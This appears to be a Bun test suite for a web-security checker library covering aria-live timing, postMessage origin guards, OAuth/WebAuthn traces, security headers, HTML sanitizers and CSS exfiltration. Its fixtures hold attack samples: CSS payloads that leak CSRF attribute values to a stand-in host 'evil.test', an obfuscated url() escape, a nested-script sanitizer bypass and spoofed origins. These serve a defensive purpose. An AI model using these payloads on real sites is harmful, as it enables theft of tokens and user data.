// Domain checker tests: aria-live, postMessage, headers, sanitizer, and CSS exfiltration.
import { describe, expect, test } from "bun:test"
import { verifyAriaLiveAutomaton, verifyAriaLiveTrace } from "../src/check/aria-live"
import { checkIframeSandbox, checkOAuthTrace, checkOriginGuard, checkOutboundPostMessage, checkWebAuthnTrace } from "../src/check/postmessage"
import { verifyHeaderPolicies } from "../src/check/headers"
import { applyTransducer, verifySanitizer } from "../src/check/sanitizer"
import { verifyCssExfilSurface } from "../src/check/css-exfil"

describe("P16b aria-live temporal verifier", () => {
  test("passes pre-mounted region with bounded announcement rate", () => {
    const report = verifyAriaLiveTrace([
      { kind: "mount", regionId: "status", politeness: "polite", timeMs: 0 },
      { kind: "announce", regionId: "status", message: "Saved", timeMs: 50 },
      { kind: "announce", regionId: "status", message: "Synced", timeMs: 600 },
      { kind: "unmount", regionId: "status", timeMs: 1200 },
    ])
    expect(report.ok).toBe(true)
    expect(report.proofLevel).toBe("model-checked")
    expect(report.findings).toEqual([])
  })

  test("catches same-tick mount+announce, rate storm, and assertive storm", () => {
    const report = verifyAriaLiveTrace(
      [
        { kind: "mount", regionId: "alerts", politeness: "assertive", timeMs: 0 },
        { kind: "announce", regionId: "alerts", message: "Err 1", timeMs: 0 },
        { kind: "announce", regionId: "alerts", message: "Err 2", timeMs: 100 },
        { kind: "announce", regionId: "alerts", message: "Err 3", timeMs: 200 },
        { kind: "announce", regionId: "alerts", message: "Err 4", timeMs: 300 },
        { kind: "unmount", regionId: "alerts", timeMs: 310 },
      ],
      { maxAnnouncementsPerWindow: 3, maxAssertivePerWindow: 2, windowMs: 1000, minPreMountLeadMs: 16, minPostAnnouncePersistMs: 50 }
    )
    expect(report.ok).toBe(false)
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("announce-on-mount-tick")
    expect(codes).toContain("rate-limit-storm")
    expect(codes).toContain("assertive-storm")
    expect(codes).toContain("unmount-before-persist")
  })

  test("model-checks aria-live lifecycle automaton", () => {
    const bad = verifyAriaLiveAutomaton(
      {
        initial: "idle",
        states: ["idle", "mounted"],
        transitions: [
          { from: "idle", to: "mounted", event: "mount" },
          { from: "mounted", to: "mounted", event: "announce" },
        ],
      },
      "toast"
    )
    expect(bad.ok).toBe(false)
    expect(bad.findings[0]?.code).toBe("announce-on-mount-tick")

    const good = verifyAriaLiveAutomaton(
      {
        initial: "idle",
        states: ["idle", "mounted", "ready"],
        transitions: [
          { from: "idle", to: "mounted", event: "mount" },
          { from: "mounted", to: "ready", event: "tick", dtMs: 16 },
          { from: "ready", to: "ready", event: "announce", dtMs: 400 },
        ],
      },
      "toast"
    )
    expect(good.ok).toBe(true)
  })
})

describe("P21 postMessage DFA origin refuter & auth traces", () => {
  test("refutes includes('app.example') with concrete spoofed origin witness", () => {
    const res = checkOriginGuard({ kind: "includes", substring: "app.example" }, ["https://app.example"])
    expect(res.ok).toBe(false)
    expect(res.status).toBe("refuted")
    expect(res.witness).toBe("https://app.example.attacker.test")
    expect(res.witness?.includes("app.example")).toBe(true)
  })

  test("refutes startsWith, endsWith, and unescaped regex dot", () => {
    const starts = checkOriginGuard({ kind: "startsWith", prefix: "https://app.example" }, ["https://app.example"])
    expect(starts.ok).toBe(false)
    expect(starts.witness).toBeDefined()
    expect(starts.witness?.startsWith("https://app.example")).toBe(true)
    expect(starts.witness).not.toBe("https://app.example")

    const ends = checkOriginGuard({ kind: "endsWith", suffix: "app.example" }, ["https://app.example"])
    expect(ends.ok).toBe(false)
    expect(ends.witness?.endsWith("app.example")).toBe(true)

    const regex = checkOriginGuard({ kind: "regex", pattern: "^https://app.example$" }, ["https://app.example"])
    expect(regex.ok).toBe(false)
    expect(regex.witness).toBeDefined()
    expect(regex.witness).not.toBe("https://app.example")
  })

  test("proves exact allowlist and properly escaped anchored regex", () => {
    const exact = checkOriginGuard({ kind: "allowlist", values: ["https://app.example"] }, ["https://app.example", "https://admin.example"])
    expect(exact.ok).toBe(true)
    expect(exact.status).toBe("proved")

    const safeRegex = checkOriginGuard({ kind: "regex", pattern: "^https://app\\.example$" }, ["https://app.example"])
    expect(safeRegex.ok).toBe(true)
    expect(safeRegex.status).toBe("proved")
  })

  test("checks outbound targetOrigin, iframe sandbox, OAuth PKCE, and WebAuthn traces", () => {
    expect(checkOutboundPostMessage([{ location: "a.ts:10", targetOrigin: "*" }]).ok).toBe(false)
    expect(checkOutboundPostMessage([{ location: "a.ts:10", targetOrigin: "https://app.example", validatedOrigin: true }]).ok).toBe(true)

    expect(checkIframeSandbox([{ id: "embed", trustedOrigin: false, sandbox: ["allow-scripts", "allow-same-origin"] }]).ok).toBe(false)
    expect(checkIframeSandbox([{ id: "embed", trustedOrigin: false, sandbox: ["allow-scripts"] }]).ok).toBe(true)

    const badOauth = checkOAuthTrace([
      { kind: "authorize", state: "short", codeChallenge: "abc", codeChallengeMethod: "plain" },
      { kind: "callback", state: "wrong" },
    ])
    expect(badOauth.ok).toBe(false)

    const goodOauth = checkOAuthTrace([
      { kind: "authorize", state: "0123456789abcdef0123", codeChallenge: "challenge-xyz", codeChallengeMethod: "S256" },
      { kind: "callback", state: "0123456789abcdef0123" },
      { kind: "tokenExchange", codeVerifier: "v".repeat(43) },
    ])
    expect(goodOauth.ok).toBe(true)

    const badWebAuthn = checkWebAuthnTrace(
      [
        { kind: "challenge", challenge: "c".repeat(24), rpId: "evil.example" },
        { kind: "assertion", challenge: "c".repeat(24), rpId: "app.example", origin: "https://app.example", userVerified: true },
        { kind: "assertion", challenge: "c".repeat(24), rpId: "app.example", origin: "https://app.example", userVerified: true },
      ],
      { expectedRpId: "app.example", expectedOrigins: ["https://app.example"], requireUserVerification: true }
    )
    expect(badWebAuthn.ok).toBe(false)
  })
})

describe("P22 WebSpec/XSinator multi-header composition checker", () => {
  test("passes hardened sensitive route and emits SMT2 model", () => {
    const report = verifyHeaderPolicies([
      {
        route: "/api/account",
        sensitive: true,
        contentType: "json",
        headers: {
          "Cross-Origin-Resource-Policy": "same-origin",
          "Cross-Origin-Opener-Policy": "same-origin",
          "Content-Security-Policy": "frame-ancestors 'none'",
          "X-Content-Type-Options": "nosniff",
          "Set-Cookie": "sid=abc; HttpOnly; Secure; SameSite=Strict",
        },
        setsCookie: true,
      },
    ])
    expect(report.ok).toBe(true)
    expect(report.exposedOracles["/api/account"]).toEqual([])
    expect(report.blockedOracles["/api/account"]?.length).toBe(5)
    expect(report.smt2).toContain("(set-logic QF_BOOL)")
    expect(report.smt2).toContain("(check-sat)")
  })

  test("detects XS-Leak header gaps, wildcard CORS+creds, and insecure SameSite cookie", () => {
    const report = verifyHeaderPolicies([
      {
        route: "/api/me",
        sensitive: true,
        contentType: "json",
        headers: {
          "Access-Control-Allow-Origin": "*",
          "Access-Control-Allow-Credentials": "true",
          "Set-Cookie": "sid=1; SameSite=None",
        },
        setsCookie: true,
      },
    ])
    expect(report.ok).toBe(false)
    expect(report.exposedOracles["/api/me"]).toEqual(["img", "script", "iframe", "window.open", "fetch-no-cors"])
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("cors-wildcard-credentials")
    expect(codes).toContain("cookie-samesite-insecure")
  })
})

describe("P24a sanitizer FST output-safety & scoped idempotence checker", () => {
  test("accepts valid non-idempotent escapeHtml without requiring idempotence", () => {
    const escapeHtml = {
      name: "escapeHtml",
      kind: "escaper" as const,
      rules: [
        { from: "&", to: "&amp;" },
        { from: "<", to: "&lt;" },
        { from: ">", to: "&gt;" },
        { from: '"', to: "&quot;" },
        { from: "'", to: "&#39;" },
      ],
      forbiddenOutputChars: ["<", ">", '"', "'"],
      forbiddenPatterns: [/&(?!(?:amp|lt|gt|quot|#39|#x27);)/],
    }
    expect(applyTransducer(escapeHtml, "&")).toBe("&amp;")
    expect(applyTransducer(escapeHtml, "&amp;")).toBe("&amp;amp;")

    const report = verifySanitizer(escapeHtml)
    expect(report.ok).toBe(true)
    expect(report.idempotence.checked).toBe(false)
    expect(report.idempotence.ok).toBe(true)
  })

  test("rejects buggy escaper and non-idempotent single-pass normalizer", () => {
    const buggy = verifySanitizer({
      name: "incompleteHtml",
      kind: "escaper",
      rules: [{ from: "<", to: "&lt;" }],
      forbiddenOutputChars: ["<", ">"],
    })
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.some((f) => f.witness === ">")).toBe(true)

    const normalize = {
      name: "stripScriptOnce",
      kind: "normalizer",
      rules: [{ from: "<script>", to: "" }],
    } as const
    const badNorm = verifySanitizer(normalize)
    expect(badNorm.ok).toBe(false)
    expect(badNorm.idempotence.checked).toBe(true)
    expect(badNorm.idempotence.ok).toBe(false)
    const witness = badNorm.idempotence.witness!
    expect(witness).toHaveLength(2 * normalize.rules[0].from.length)
    expect(applyTransducer(normalize, witness)).toBe(badNorm.idempotence.firstOutput!)
    expect(applyTransducer(normalize, badNorm.idempotence.firstOutput!)).toBe(badNorm.idempotence.secondOutput!)
    expect(applyTransducer(normalize, "<scr<script>ipt>")).toBe("<script>")
    expect(badNorm.idempotence.firstOutput).toBe("<script>")
    expect(badNorm.idempotence.secondOutput).toBe("")
  })
})

describe("P26 CSS exfiltration surface checker", () => {
  test("flags sensitive attribute selectors, exposed attrs, and strips external fetches", () => {
    const css = `
      @import url("https://evil.test/steal.css");
      @font-face { font-family: leak; src: url("https://evil.test/font.woff2"); }
      input[value^="s"]:has([data-csrf^="a"]) { background: url("https://evil.test/s"); }
      .icon { mask-image: url(#local-icon); }
      .obf { background: \\75 rl("https://evil.test/obf"); }
    `
    const report = verifyCssExfilSurface(css, {
      hasUntrustedCss: true,
      exposedDomAttributes: ["data-token", "class"],
      allowLocalFragmentUrls: true,
    })
    expect(report.ok).toBe(false)
    expect(report.strippedCount).toBeGreaterThanOrEqual(4)
    expect(report.sanitizedCss).not.toContain("evil.test")
    expect(report.sanitizedCss).toContain("url(#local-icon)")
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("sensitive-attribute-exposed")
    expect(codes).toContain("sensitive-attribute-selector")
    expect(codes).toContain("external-import")
    expect(codes).toContain("external-font-face")
    expect(codes).toContain("obfuscated-css-url")
  })
})
